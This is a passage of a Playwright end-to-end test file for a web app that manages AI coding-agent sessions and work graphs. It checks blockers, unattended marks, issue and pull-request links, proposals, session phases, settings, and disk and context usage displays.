  await page.getByRole('option', { name: 'done' }).click();
  await page.keyboard.press('Escape');
  await expect(ready.getByTestId('work-item')).toHaveText([/Build/, /Ship/]);
  // Done, it leaves the tree until done and dropped items are asked for.
  await expect(workItemIn(page, 'work-tree', 'Design')).toHaveCount(0);
  await page.getByRole('checkbox', { name: 'Show done and dropped items' }).click();
  await expect(workItemIn(page, 'work-tree', 'Design').getByTestId('work-state')).toHaveAttribute('data-state', 'done');

  // A finished blocker blocks nothing: Build's row no longer names Design.
  await expect(workItemIn(page, 'work-tree', 'Build').getByTestId('blocked-by')).toHaveCount(0);
  // What blocks an item blocks its parts too: Docs, part of Ship, waits on what blocks Ship.
  await page.getByRole('textbox', { name: 'New item' }).fill('Docs');
  await page.getByRole('combobox', { name: 'Part of' }).click();
  await page.getByRole('option', { name: 'Ship' }).click();
  await page.getByRole('button', { name: 'Add', exact: true }).click();
  await expect(workItemIn(page, 'work-ready', 'Docs')).toBeVisible();
  const ship = await openWorkItem(page, 'Ship');
  await ship.getByRole('button', { name: 'Add a blocker' }).click();
  await ship.getByRole('combobox', { name: 'Blocker' }).click();
  await page.getByRole('option', { name: 'Build' }).click();
  await ship.getByRole('button', { name: 'Block' }).click();
  await page.keyboard.press('Escape');
  await expect(workItemIn(page, 'work-ready', 'Docs')).toHaveCount(0);
  await expect(workItemIn(page, 'work-tree', 'Docs').getByTestId('blocked-by')).toHaveText('Blocked by Build (through Ship)');

  // Parts sit under what they're part of.
  await page.getByRole('textbox', { name: 'New item' }).fill('Tests');
  await page.getByRole('combobox', { name: 'Part of' }).click();
  await page.getByRole('option', { name: 'Ship' }).click();
  await page.getByRole('button', { name: 'Add', exact: true }).click();
  const tests = page.getByTestId('work-tree').locator('[data-testid="work-item"][data-title="Tests"]');
  await expect(tests).toHaveAttribute('style', /padding-inline-start: 1\.25rem/);
  // The tree folds parts away, and remembers it.
  await expect(workItemIn(page, 'work-tree', 'Ship').getByTestId('work-progress')).toHaveText('0/2');
  await page.getByRole('button', { name: 'Hide the parts of Ship' }).click();
  await expect(tests).toHaveCount(0);
  await page.reload();
  await expect(workItemIn(page, 'work-tree', 'Ship')).toBeVisible();
  await expect(tests).toHaveCount(0);
  // A filter finds it anyway, with what it's part of.
  await page.getByRole('textbox', { name: 'Filter items' }).fill('tes');
  await expect(page.getByTestId('work-tree').getByTestId('work-item')).toHaveText([/Ship/, /Tests/]);
});

test('an item waits for a date, or for a while after its blocker is done, off the ready list until then', async ({ page }) => {
  await workGraph(page, ['Deploy', 'Report', 'Later']);
  const ready = page.getByTestId('work-ready');

  // Report waits a week after Deploy is done.
  const report = await openWorkItem(page, 'Report');
  await report.getByRole('button', { name: 'Add a blocker' }).click();
  await report.getByRole('combobox', { name: 'Blocker' }).click();
  await page.getByRole('option', { name: 'Deploy' }).click();
  await report.getByTestId('work-blocker-days').fill('7');
  await report.getByRole('button', { name: 'Block' }).click();
  await expect(report.getByTestId('work-blocker-delay')).toHaveText("and 7 days after it's done");
  await page.keyboard.press('Escape');

  // Later waits for a date.
  const later = await openWorkItem(page, 'Later');
  await later.getByRole('button', { name: 'Wait until a date' }).click();
  await later.getByTestId('work-until').fill('2099-12-20T09:00');
  await later.getByRole('button', { name: 'Wait', exact: true }).click();
  await expect(later.getByTestId('work-blocked-until')).toContainText('The date:');
  await expect(later.getByTestId('work-history')).toContainText('blocked it until');
  await page.keyboard.press('Escape');
  await expect(ready.getByTestId('work-item')).toHaveText([/Deploy/]);
  await expect(workItemIn(page, 'work-tree', 'Later').getByTestId('work-waits-until')).toContainText('Waits until');

  // Deploy done, Report still waits: a week's time blocker holds it, not work.
  const deploy = await openWorkItem(page, 'Deploy');
  await deploy.getByRole('combobox', { name: 'State' }).click();
  await page.getByRole('option', { name: 'done' }).click();
  await page.keyboard.press('Escape');
  await expect(ready.getByTestId('work-item')).toHaveCount(0);
  await expect(workItemIn(page, 'work-tree', 'Report').getByTestId('blocked-by')).toHaveCount(0);
  await expect(workItemIn(page, 'work-tree', 'Report').getByTestId('work-waits-until')).toBeVisible();

  // Clearing the date lets Later go at once.
  const again = await openWorkItem(page, 'Later');
  await again.getByRole('button', { name: 'Stop waiting for the date' }).click();
  await expect(again.getByTestId('work-blocked-until')).toHaveCount(0);
  await page.keyboard.press('Escape');
  await expect(ready.getByTestId('work-item')).toHaveText([/Later/]);
});

test('an item marked to run unattended says so in the ready list, and editing can clear it', async ({ page }) => {
  await workGraph(page, ['Bump deps', 'Pick an API']);
  const row = (title: string) => workItemIn(page, 'work-ready', title);
  await expect(row('Bump deps').getByTestId('work-to-look-at')).toBeVisible();

  const item = await openWorkItem(page, 'Bump deps');
  await item.getByRole('checkbox', { name: 'Ready to run unattended' }).click();
  await expect(item.getByTestId('work-history')).toContainText('marked it ready to run unattended');
  await page.keyboard.press('Escape');
  await expect(row('Bump deps').getByTestId('work-unattended')).toBeVisible();
  await expect(row('Bump deps').getByTestId('work-to-look-at')).toHaveCount(0);
  await expect(row('Pick an API').getByTestId('work-to-look-at')).toBeVisible();

  // Editing, the box starts ticked: unticked, the save clears it.
  const again = await openWorkItem(page, 'Bump deps');
  await again.getByRole('button', { name: 'Edit', exact: true }).click();
  await again.getByRole('textbox', { name: 'Description' }).fill('Which major versions?');
  await again.getByRole('checkbox', { name: 'Ready to run unattended' }).click();
  await again.getByRole('button', { name: 'Save' }).click();
  await expect(again.getByTestId('work-history')).toContainText('cleared its unattended mark');
  await expect(again.getByRole('checkbox', { name: 'Ready to run unattended' })).not.toBeChecked();
  await page.keyboard.press('Escape');
  await expect(row('Bump deps').getByTestId('work-to-look-at')).toBeVisible();
});

test("an item opened from another's detail shows its own history, whichever answers last", async ({ page }) => {
  const name = await workGraph(page, ['Parent', 'Child']);
  const graph = (await (await page.request.get('/api/v1/work/graphs')).json()).find((g: { name: string }) => g.name === name).id;
  const ids: Record<string, string> = Object.fromEntries(
    (await (await page.request.get(`/api/v1/work/graphs/${graph}`)).json()).items.map((i: { id: string; title: string }) => [i.title, i.id]),
  );
  await page.request.post(`/api/v1/work/items/${ids.Child}/move`, { data: { parent_id: ids.Parent } });
  await page.request.patch(`/api/v1/work/items/${ids.Parent}`, { data: { unattended: true } });
  await page.reload();

  // Parent's history answers only after Child's.
  let release = () => {};
  const held = new Promise<void>((resolve) => (release = resolve));
  await page.route(`**/api/v1/work/items/${ids.Parent}/history`, async (route) => {
    await held;
    await route.continue();
  });
  const parent = await openWorkItem(page, 'Parent');
  await parent.getByTestId('work-history').getByText('History').click();
  await parent.getByTestId('work-parts').getByRole('button', { name: 'Child' }).click();
  const child = page.getByTestId('work-item-detail');
  await expect(child.getByTestId('work-item-path')).toContainText('Parent');
  await child.getByTestId('work-history').getByText('History').click();
  await expect(child.getByTestId('work-event')).toHaveCount(2);
  const late = page.waitForResponse(`**/api/v1/work/items/${ids.Parent}/history`);
  release();
  await late;
  await expect(child.getByTestId('work-history')).not.toContainText('marked it ready to run unattended');
  await expect(child.getByTestId('work-event')).toHaveCount(2);
});

test("a link to an issue on a Forgejo that no bot's token reaches says it isn't followed", async ({ page }) => {
  await workGraph(page, ['Fix the build']);
  const detail = await openWorkItem(page, 'Fix the build');
  await detail.getByRole('button', { name: 'Add a link' }).click();
  await detail.getByRole('textbox', { name: 'Target' }).fill('git.example.com/o/r#3');
  await detail.getByRole('combobox', { name: 'Link' }).click();
  await page.getByRole('option', { name: 'Issue' }).click();
  await detail.getByRole('button', { name: 'Add link' }).click();
  const issue = detail.getByTestId('work-links').getByRole('link', { name: 'Issue git.example.com/o/r#3' });
  await expect(issue).toHaveAttribute('href', 'https://git.example.com/o/r/issues/3');
  await expect(detail.getByTestId('link-unfollowed')).toContainText("no bot's token of yours on its Forgejo reaches git.example.com/o/r");
});

test("an item's detail links, changes and undoes from its history", async ({ page }) => {
  await workGraph(page, ['Fix the build']);
  const detail = await openWorkItem(page, 'Fix the build');

  // A completing pull request: it opens on GitHub, and makes the item active.
  await detail.getByRole('button', { name: 'Add a link' }).click();
  await detail.getByRole('textbox', { name: 'Target' }).fill('bo0tzz/sloppod#12');
  await detail.getByRole('combobox', { name: 'Link' }).click();
  await page.getByRole('option', { name: 'Pull request' }).click();
  await detail.getByRole('button', { name: 'Add link' }).click();
  const pull = detail.getByTestId('work-links').getByRole('link', { name: 'Pull request bo0tzz/sloppod#12' });
  await expect(pull).toHaveAttribute('href', 'https://github.com/bo0tzz/sloppod/pull/12');
  await expect(detail.getByTestId('link-unfollowed')).toHaveCount(0);
  await expect(detail.getByRole('combobox', { name: 'State' })).toContainText('active');

  // Edited, then undone from the history.
  await detail.getByRole('button', { name: 'Edit', exact: true }).click();
  await detail.getByRole('textbox', { name: 'Title' }).fill('Fix the flaky build');
  await detail.getByRole('button', { name: 'Save' }).click();
  await expect(page.getByRole('dialog').getByRole('paragraph').first()).toHaveText('Fix the flaky build');
  await detail.getByTestId('work-history').getByText('History').click();
  const renamed = detail.getByTestId('work-event').filter({ hasText: 'renamed it' });
  await renamed.getByRole('button', { name: 'Undo' }).click();
  await expect(page.getByRole('dialog').getByRole('paragraph').first()).toHaveText('Fix the build');
  // The rules' own change has no undo; it follows the link.
  await expect(detail.getByTestId('work-event').filter({ hasText: '(by the rules)' }).getByRole('button', { name: 'Undo' })).toHaveCount(0);

  // Merged: the owner says so on the link, and the item is done by it.
  await detail.getByTestId('work-links').getByRole('combobox').first().click();
  await page.getByRole('option', { name: 'finished' }).click();
  await expect(detail.getByRole('combobox', { name: 'State' })).toContainText('done');
  // Reopened, it's active again.
  await detail.getByTestId('work-links').getByRole('combobox').first().click();
  await page.getByRole('option', { name: 'open', exact: true }).click();
  await expect(detail.getByRole('combobox', { name: 'State' })).toContainText('active');

  // Done by hand isn't allowed while the pull request decides; dropping is.
  await detail.getByRole('combobox', { name: 'State' }).click();
  await page.getByRole('option', { name: 'done' }).click();
  await expect(detail).toContainText("it's done when its completing links are finished");
  await detail.getByRole('combobox', { name: 'State' }).click();
  await page.getByRole('option', { name: 'dropped' }).click();
  await page.keyboard.press('Escape');
  await expect(workItemIn(page, 'work-tree', 'Fix the build')).toHaveCount(0);
  await page.getByRole('checkbox', { name: 'Show done and dropped items' }).click();
  await expect(workItemIn(page, 'work-tree', 'Fix the build').getByTestId('work-state')).toHaveAttribute('data-state', 'dropped');
});

test('items rerank by dragging, and the home page shows what is ready', async ({ page }) => {
  const name = await workGraph(page, ['First', 'Second', 'Third']);
  const tree = page.getByTestId('work-tree').getByTestId('work-tree-item');
  await tree.filter({ hasText: 'Third' }).dragTo(tree.filter({ hasText: 'First' }));
  await expect(page.getByTestId('work-ready').getByTestId('work-item')).toHaveText([/Third/, /First/, /Second/]);
  // Without dragging, from an item's detail.
  const second = await openWorkItem(page, 'Second');
  await second.getByRole('button', { name: 'Move up' }).click();
  await page.keyboard.press('Escape');
  await expect(page.getByTestId('work-ready').getByTestId('work-item')).toHaveText([/Third/, /Second/, /First/]);

  await page.goto('/');
  const frontier = page.locator(`[data-testid="work-frontier-graph"][data-graph="${name}"]`);
  await expect(frontier.getByRole('link')).toHaveText([name, 'Third', 'Second', 'First']);
  await frontier.getByRole('link', { name }).click();
  await expect(page.getByTestId('session-title')).toHaveText(name);
  // An item opens where it is in its graph.
  await page.goto('/');
  await frontier.getByRole('link', { name: 'Second' }).click();
  await expect(page.getByRole('dialog')).toContainText('Second');
  await expect(page.getByTestId('work-item-detail')).toBeVisible();
});

test('the home page says how many swept issues wait in a graph’s Inbox, and opens it', async ({ page }) => {
  const name = await workGraph(page, ['Planned']);
  const graph = (await (await page.request.get('/api/v1/work/graphs')).json()).find((g: { name: string }) => g.name === name).id;
  await page.goto('/');
  const frontier = page.locator(`[data-testid="work-frontier-graph"][data-graph="${name}"]`);
  await expect(frontier.getByRole('link', { name: 'Planned' })).toBeVisible();
  await expect(frontier.getByTestId('work-inbox')).toHaveCount(0);

  await page.request.post('/_mock/inbox', { data: { graph, titles: ['Flaky test', 'Unpruned deliveries'] } });
  await page.reload();
  await expect(frontier.getByTestId('work-inbox')).toHaveText('Inbox: 2 issues to triage');
  await frontier.getByTestId('work-inbox').click();
  await expect(page.getByRole('dialog')).toContainText('Inbox');
  await expect(page.getByTestId('work-item-detail')).toContainText('Flaky test');
});

test('a work graph is renamed from its page, and a name taken already is refused', async ({ page }) => {
  const taken = await workGraph(page, []);
  const name = await workGraph(page, ['Design']);
  await page.getByRole('button', { name: 'Rename graph' }).click();
  const dialog = page.getByTestId('rename-work-graph');
  const field = dialog.getByRole('textbox', { name: 'Name' });
  await expect(field).toHaveValue(name);
  await field.fill(taken);
  await page.getByRole('button', { name: 'Rename', exact: true }).click();
  await expect(dialog).toContainText(`you have a graph called ${taken} already`);
  await expect(page.getByTestId('session-title')).toHaveText(name);

  await field.fill(`${name}-renamed`);
  await page.getByRole('button', { name: 'Rename', exact: true }).click();
  await expect(page.getByRole('dialog')).toBeHidden();
  await expect(page.getByTestId('session-title')).toHaveText(`${name}-renamed`);
  await page.goto('/work');
  await expect(page.getByTestId('work-graphs').getByRole('link', { name: `${name}-renamed` })).toBeVisible();
});

test('a work graph is deleted from its page once its name is typed', async ({ page }) => {
  const name = await workGraph(page, ['Design', 'Build']);
  await page.getByRole('button', { name: 'Delete graph' }).click();
  const dialog = page.getByTestId('delete-work-graph');
  await expect(dialog).toContainText(`This deletes ${name} with its 2 items`);
  const remove = page.getByRole('button', { name: 'Delete', exact: true });
  await expect(remove).toBeDisabled();
  const field = dialog.getByRole('textbox', { name: "Type the graph's name to confirm" });
  await field.fill(`${name}x`);
  await expect(remove).toBeDisabled();

  // Cancelling keeps it.
  await page.getByRole('button', { name: 'Cancel' }).click();
  await expect(page.getByRole('dialog')).toBeHidden();
  await expect(page.getByTestId('work-tree').getByRole('button', { name: 'Design', exact: true })).toBeVisible();

  await page.getByRole('button', { name: 'Delete graph' }).click();
  await field.fill(name);
  await remove.click();
  await expect(page).toHaveURL(/\/work$/);
  await expect(page.getByTestId('work-graphs')).toBeVisible();
  await expect(page.getByTestId('work-graphs').getByRole('link', { name, exact: true })).toHaveCount(0);
});

test('work graphs are a click away in the sidebar', async ({ page }) => {
  await page.goto('/settings');
  await page.getByTestId('sidebar').getByRole('link', { name: 'Work', exact: true }).click();
  await expect(page).toHaveURL(/\/work$/);
  await expect(page.getByTestId('work-graphs')).toBeVisible();
});

test.describe('work on a phone', () => {
  test.use({ viewport: { width: 390, height: 844 } });

  test('a work graph and an item fit, and change', async ({ page }) => {
    await page.goto('/');
    await page.getByRole('link', { name: 'Work', exact: true }).click();
    await expect(page).toHaveURL(/\/work$/);
    await workGraph(page, ['Read the issue', 'Write the fix']);
    const fits = async () => page.evaluate(() => document.documentElement.scrollWidth <= window.innerWidth);
    expect(await fits()).toBe(true);
    const detail = await openWorkItem(page, 'Write the fix');
    expect(await fits()).toBe(true);
    await detail.getByRole('button', { name: 'Move up' }).click();
    await page.keyboard.press('Escape');
    await expect(page.getByTestId('work-ready').getByTestId('work-item')).toHaveText([/Write the fix/, /Read the issue/]);
  });
});

test('saves the model sub-sessions run on', async ({ page }) => {
  const defaults = page.getByTestId('session-defaults');
  const field = defaults.getByRole('combobox', { name: 'Sub-sessions' });
  await page.goto('/settings');
  await expect(field).toContainText('A cheaper model (Sonnet)');
  await field.click();
  await page.getByRole('option', { name: 'The same as their parent', exact: true }).click();
  await defaults.getByRole('button', { name: 'Save' }).click();
  await expect(defaults.getByRole('button', { name: 'Save' })).toBeDisabled();
  await page.reload();
  await expect(field).toContainText('The same as their parent');
  const settings: { sub_session_model: string | null; model: string | null } = await (
    await page.request.get('/api/v1/settings')
  ).json();
  expect(settings.sub_session_model).toBe('parent');
  expect(settings.model).toBeNull();
  await page.request.put('/api/v1/settings', { data: { sub_session_model: null } });
});

test('a selection runs from one message across tool calls to the next', async ({ page }) => {
  // Tall enough for the whole transcript, so the drag needs no scrolling.
  await page.setViewportSize({ width: 1280, height: 2000 });
  await createSession(page, 'Select across turns in sloppod');
  await finishTurn(page);
  // The tool calls are folded away unless opened; open them, as the selection takes them in.
  await expandFolds(page);

  // From a message, past the tool calls after it, to the last message: copied as on any page, tool calls included.
  const before = agentMessages(page).filter({ hasText: 'Reconnects use a fixed' });
  const after = agentMessages(page).filter({ hasText: FINAL });
  const from = (await before.locator('p').first().boundingBox())!;
  const to = (await after.locator('p').last().boundingBox())!;
  expect(from.y).toBeGreaterThanOrEqual(0);
  expect(to.y + to.height).toBeLessThanOrEqual(page.viewportSize()!.height);
  // On the first line of one and the last of the other, not the gap between lines.
  await page.mouse.move(from.x + 1, from.y + 8);
  await page.mouse.down();
  await page.mouse.move(to.x + to.width - 1, to.y + to.height - 8, { steps: 20 });
  await page.mouse.up();

  const selected = await page.evaluate(() => window.getSelection()?.toString() ?? '');
  expect(selected).toMatch(/^Reconnects use a fixed/);
  expect(selected).toContain('npm test -- reconnect');
  expect(selected).toMatch(/approve it\.?\s*$/);
});

test('sub-sessions can follow their parent before the agent has listed models', async ({ page }) => {
  await page.request.post('/_mock/models?offered=0');
  try {
    const defaults = page.getByTestId('session-defaults');
    await page.goto('/settings');
    // The default model has nothing to choose from yet, so it's typed in.
    await expect(defaults.getByRole('textbox', { name: 'Model' })).toBeVisible();
    const field = defaults.getByRole('combobox', { name: 'Sub-sessions' });
    await field.click();
    await page.getByRole('option', { name: 'The same as their parent', exact: true }).click();
    await defaults.getByRole('button', { name: 'Save' }).click();
    await expect(defaults.getByRole('button', { name: 'Save' })).toBeDisabled();
    const settings: { sub_session_model: string | null } = await (await page.request.get('/api/v1/settings')).json();
    expect(settings.sub_session_model).toBe('parent');
  } finally {
    await page.request.put('/api/v1/settings', { data: { sub_session_model: null } });
    await page.request.post('/_mock/models');
  }
});

test('saves the instructions all sessions get', async ({ page }) => {
  const section = page.getByTestId('instructions-setting');
  const save = section.getByRole('button', { name: 'Save' });
  await page.goto('/settings');
  await expect(save).toBeDisabled();
  await section.getByRole('textbox', { name: 'Instructions' }).fill('  - Only comment code for intent a reader could not infer.\n');
  await save.click();
  await expect(save).toBeDisabled();
  await page.reload();
  await expect(section.getByRole('textbox', { name: 'Instructions' })).toHaveValue(
    '- Only comment code for intent a reader could not infer.',
  );
  const settings: { instructions: string | null } = await (await page.request.get('/api/v1/settings')).json();
  expect(settings.instructions).toBe('- Only comment code for intent a reader could not infer.');
  await page.request.put('/api/v1/settings', { data: { instructions: null } });
});

test('what is typed while the instructions save is kept', async ({ page }) => {
  const section = page.getByTestId('instructions-setting');
  const field = section.getByRole('textbox', { name: 'Instructions' });
  const save = section.getByRole('button', { name: 'Save' });
  await page.goto('/settings');
  let release = () => {};
  const held = new Promise<void>((resolve) => (release = resolve));
  await page.route('**/api/v1/settings', async (route) => {
    if (route.request().method() === 'PUT') await held;
    await route.continue();
  });
  await field.fill('First line.');
  await save.click();
  await field.fill('First line.\nSecond line.');
  release();
  await expect(page.getByText('Saved your instructions')).toBeVisible();
  await expect(field).toHaveValue('First line.\nSecond line.');
  await expect(save).toBeEnabled();
  await page.unroute('**/api/v1/settings');
  await page.request.put('/api/v1/settings', { data: { instructions: null } });
});

test('a work-plan proposal reads as what it changes', async ({ page }) => {
  const graph = '0192f000-0000-7000-8000-000000000001';
  const add = async (title: string) => {
    const description = title === 'Parser work' ? 'Done when it parses the spec.' : '';
    const created = await page.request.post(`/api/v1/work/graphs/${graph}/items`, { data: { title, description } });
    expect(created.status()).toBe(201);
  };
  for (const title of ['Parser work', 'Write the parser', 'Old exporter']) await add(title);
  await createSession(page, 'Plan the work');

  const card = page.getByTestId('proposal-card');
  await expect(card.getByTestId('proposal-card-title')).toHaveText('Plan for sloppod: move 1 item, drop 1, mark unattended 1');
  await expect(card).toContainText('Work plan');
  await expect(card).toContainText('The parser comes first now');
  await card.getByRole('button', { name: 'Review' }).click();

  const dialog = page.getByRole('dialog');
  await expect(dialog.getByTestId('proposal-title')).toHaveText('Plan for sloppod: move 1 item, drop 1, mark unattended 1');
  await expect(dialog.getByTestId('proposal-reason')).toHaveText('The parser comes first now, and the old exporter is superseded.');
  await expect(dialog.getByTestId('plan-change')).toHaveText([
    'Move “Write the parser” to the top of “Parser work”',
    'Drop “Old exporter”',
    /^Mark “Parser work” ready to run unattended/,
  ]);
  // A mark shows the description it approves.
  await expect(dialog.getByTestId('plan-change-description')).toHaveText('Done when it parses the spec.');
  await expect(dialog.getByTestId('proposal-payload')).toHaveCount(0);
});

test('a proposal of a kind the UI does not know reads by its summary', async ({ page }) => {
  await createSession(page, 'Propose something new');

  const card = page.getByTestId('proposal-card');
  await expect(card.getByTestId('proposal-card-title')).toHaveText('a widget for the future');
  await card.getByRole('button', { name: 'Review' }).click();
  const dialog = page.getByRole('dialog');
  await expect(dialog.getByTestId('proposal-title')).toHaveText('a widget for the future');
  await expect(dialog.getByTestId('proposal-payload')).toContainText('a widget');
  await expect(dialog).not.toContainText('sloppod.example.future');
});

test('an idle session with commands running shows it is waiting on them', async ({ page }) => {
  const prompt = 'Run the tests in the background';
  await createSession(page, prompt);
  await expect(agentMessages(page).filter({ hasText: 'in the background' })).toBeVisible();

  const header = phase(page);
  await expect(header).toHaveText('Waiting on 2 commands');
  await expect(header).toHaveAttribute('data-phase', 'idle');
  await expect(header).toHaveAttribute('title', /cargo test --workspace\nnpm run build/);
  const row = page.getByTestId('session-row').filter({ hasText: prompt });
  await expect(row.getByTestId('phase')).toHaveText('Waiting on 2 commands');

  // Once they're done, it's idle again.
  const box = page.getByRole('textbox', { name: 'Prompt' });
  await box.fill('Tell me when the background work is done');
  await box.press('Enter');
  await expect(agentMessages(page).filter({ hasText: 'Both finished' })).toBeVisible();
  await expect(header).toHaveText('Idle');
  await expect(row.getByTestId('phase')).toHaveText('Idle');
});

test('an idle session with a proposal or a question waiting shows it is waiting on you', async ({ page }) => {
  await page.setViewportSize({ width: 1400, height: 900 });
  await createSession(page, 'Propose a PR for sloppod, the one to wait on');
  await finishTurn(page);
  const sidebar = page.getByRole('navigation', { name: 'Sessions' });
  const row = sidebar.getByTestId('session-row').filter({ hasText: 'Propose a PR for sloppod, the one to wait on' });
  await expect(phase(page)).toHaveText('Waiting on you');
  await expect(row.getByTestId('phase')).toHaveText('Waiting on you');
  await expect(row.getByTestId('phase')).toHaveAttribute('data-phase', 'idle');
  await expect(row.getByTestId('phase')).toHaveAttribute('title', /1 proposal/);

  // The home page says so too.
  await page.goto('/');
  await expect(page.getByTestId('session-row').filter({ hasText: 'Propose a PR for sloppod, the one to wait on' }).getByTestId('phase').first()).toHaveText(
    'Waiting on you',
  );

  // Decided, it's idle.
  await page.getByTestId('session-row').filter({ hasText: 'Propose a PR for sloppod, the one to wait on' }).first().click();
  await expect(page).toHaveURL(/\/sessions\//);
  await page.getByTestId('proposal-card').getByRole('button', { name: 'Review' }).click();
  await page.getByRole('button', { name: 'Reject…' }).click();
  await page.getByRole('button', { name: 'Reject', exact: true }).click();
  // The header follows the proposals the view already has: the runtime doesn't push the session when one is decided.
  await expect(phase(page)).toHaveText('Idle');
  await expect(row.getByTestId('phase')).toHaveText('Idle');

  // An ask_user question, which outlives the turn.
  await createSession(page, 'Use ask_user about the retry budget, and keep working');
  await expect(phase(page)).toHaveAttribute('data-phase', 'working');
  await page.getByRole('button', { name: 'Stop' }).click();
  await expect(phase(page)).toHaveAttribute('data-phase', 'idle');
  const asked = sidebar.getByTestId('session-row').filter({ hasText: 'Use ask_user about the retry budget' });
  await expect(asked.getByTestId('phase')).toHaveText('Waiting on you');
  await expect(asked.getByTestId('phase')).toHaveAttribute('title', /1 question/);
});

test('the session list follows what waits on you as it is pushed, without fetching', async ({ page }) => {
  await page.setViewportSize({ width: 1400, height: 900 });
  const prompt = 'Propose a PR for sloppod, left for the list to follow';
  const id = await createSession(page, prompt);
  await finishTurn(page);
  const row = page.getByRole('navigation', { name: 'Sessions' }).getByTestId('session-row').filter({ hasText: prompt });
  await expect(row.getByTestId('phase')).toHaveText('Waiting on you');

  // Another session shown, and the list no longer fetched: a proposal of the first one decided elsewhere has to
  // reach the list by push.
  await createSession(page, 'Say something while the list is watching');
  await finishTurn(page);
  await page.route('**/api/v1/sessions', (route) => route.abort());
  const proposals: { id: string; status: string }[] = await (await page.request.get(`/api/v1/proposals?session=${id}`)).json();
  const pending = proposals.find((proposal) => proposal.status === 'pending')!;
  await page.request.post(`/api/v1/proposals/${pending.id}/reject`, { data: {} });
  await expect(row.getByTestId('phase')).not.toHaveText('Waiting on you');
});

test('a list fetched before a push does not undo it', async ({ page }) => {
  await page.setViewportSize({ width: 1400, height: 900 });
  const prompt = 'Propose a PR for sloppod, left for a stale list to undo';
  const id = await createSession(page, prompt);
  await finishTurn(page);
  const row = page.getByRole('navigation', { name: 'Sessions' }).getByTestId('session-row').filter({ hasText: prompt });
  await expect(row.getByTestId('phase')).toHaveText('Waiting on you');
  await createSession(page, 'Say something while a list is on its way');
  await finishTurn(page);

  // A list fetch on its way, held until the proposal has been decided and the push has come: its copy of the session
  // is the one from before, with the same updated_at, as what a session waits on doesn't move it.
  let hold!: () => void;
  const held = new Promise<void>((resolve) => (hold = resolve));
  let answered!: () => void;
  const done = new Promise<void>((resolve) => (answered = resolve));
  let started = false;
  await page.route('**/api/v1/sessions', async (route) => {
    // Later fetches (the timer's) fail, so none is applied ahead of this one, which an older list never would be.
    if (started) return route.abort();
    started = true;
    await held;
    const list: { id: string; waiting: { proposals: number } }[] = await (await page.request.get('/api/v1/sessions')).json();
    for (const session of list) if (session.id === id) session.waiting = { ...session.waiting, proposals: 1 };
    await route.fulfill({ json: list });
    answered();
  });
  await page.request.post('/_mock/drop');
  await expect.poll(() => started).toBe(true);

  const proposals: { id: string; status: string }[] = await (await page.request.get(`/api/v1/proposals?session=${id}`)).json();
  const pending = proposals.find((proposal) => proposal.status === 'pending')!;
  await page.request.post(`/api/v1/proposals/${pending.id}/reject`, { data: {} });
  // Idle again once the agent has taken the decision, so the badge is the only thing a stale copy could bring back. The
  // label says Unknown meanwhile: the list's fetch, held, keeps the connection coming up. The phase itself is read.
  await expect(row.getByTestId('phase')).toHaveAttribute('data-phase', 'idle');
  hold();
  await done;
  // Long enough for the list to have been applied; not retried, as a badge that came back would only go with a fetch.
  await page.evaluate(() => new Promise((resolve) => setTimeout(resolve, 300)));
  expect(await row.getByTestId('phase').textContent()).not.toContain('Waiting on you');
});

test('arrow keys move between the rows of the session list', async ({ page }) => {
  await page.setViewportSize({ width: 1400, height: 900 });
  await createSession(page, 'First session about arrows');
  await finishTurn(page);
  await createSession(page, 'Second session about arrows');
  await finishTurn(page);
  await createSession(page, 'Third session about arrows');
  await finishTurn(page);
  const rows = page.getByRole('navigation', { name: 'Sessions' }).getByTestId('session-row').filter({ hasText: 'session about arrows' });
  await expect(rows).toHaveCount(3);

  await rows.first().focus();
  await page.keyboard.press('ArrowDown');
  await expect(rows.nth(1)).toBeFocused();
  await page.keyboard.press('ArrowDown');
  await expect(rows.nth(2)).toBeFocused();
  await page.keyboard.press('ArrowUp');
  await expect(rows.nth(1)).toBeFocused();
  await page.keyboard.press('ArrowUp');
  await expect(rows.first()).toBeFocused();

  // The first row of the list has nothing above it: the key leaves it where it is.
  const top = page.getByRole('navigation', { name: 'Sessions' }).getByTestId('session-row').first();
  await top.focus();
  await page.keyboard.press('ArrowUp');
  await expect(top).toBeFocused();
});

test("a session's disk use shows in the list, its header and Settings, and stays while it's parked", async ({ page }) => {
  const id = await createSession(page, 'Add backoff to the reconnect logic in sloppod');
  await finishTurn(page);
  const row = page.locator(`[data-testid="session-row"][href="/sessions/${id}"]`);
  await expect(row.getByTestId('session-disk')).toHaveText('700 MB');
  await expect(page.getByTestId('session-screen').getByTestId('session-disk')).toHaveText('700 MB');

  await page.goto('/settings');
  const storage = page.getByTestId('storage');
  const listed = storage.locator(`[data-testid="storage-session"][data-session="${id}"]`);
  await expect(listed.getByTestId('storage-used')).toHaveText('700 MB');
  // The volume's own size, as the cluster has it, next to what the session says it uses (#479).
  await expect(listed.getByTestId('storage-size')).toHaveText('of 20.0 GB');
  await expect(storage.getByTestId('storage-total')).toContainText(/^\d+ volumes?, .* used/);
  await listed.getByRole('button', { name: /^Park the session/ }).click();
  await expect(listed.getByRole('button', { name: /^Park the session/ })).toHaveCount(0);
  await expect(listed.getByTestId('storage-used')).toHaveText('700 MB');
});

test("a session's context use shows in its header, and past 200k in the list and as a hint to start afresh", async ({ page }) => {
  const id = await createSession(page, 'Add backoff to the reconnect logic in sloppod');
  await finishTurn(page);
  const row = page.locator(`[data-testid="session-row"][href="/sessions/${id}"]`);
  const header = page.getByTestId('session-screen').getByTestId('session-context');
  await page.request.post('/_mock/update', { data: { sessionUpdate: 'usage_update', used: 41_000, size: 1_000_000 } });
  await expect(header).toHaveText('41k / 1M');
  await expect(row.getByTestId('session-context')).toHaveCount(0);
  await expect(page.getByTestId('composer-hint')).toHaveCount(0);

  await page.request.post('/_mock/update', { data: { sessionUpdate: 'usage_update', used: 412_000, size: 1_000_000 } });
  await expect(header).toHaveText('412k / 1M');
  await expect(row.getByTestId('session-context')).toHaveText('412k');
  await expect(row.getByTestId('session-context')).toHaveAttribute('title', '412k of 1M tokens of context used');
  await expect(page.getByTestId('composer-hint')).toContainText('Start a fresh session for the next task');

  // Kept with the session, so it's there after a reload.
  await page.reload();
  await expect(header).toHaveText('412k / 1M');
});

test('Storage lists every volume: a session never measured, a reviewer, and one of no known session', async ({ page }) => {
  const [parked, reviewer] = await (await page.request.post('/_mock/unmeasured')).json();
  await page.goto('/settings');
  const storage = page.getByTestId('storage');
  const row = (id: string) => storage.locator(`[data-testid="storage-session"][data-session="${id}"]`);

  // Parked before sessions said how much they use: listed, and not measured, rather than left out.
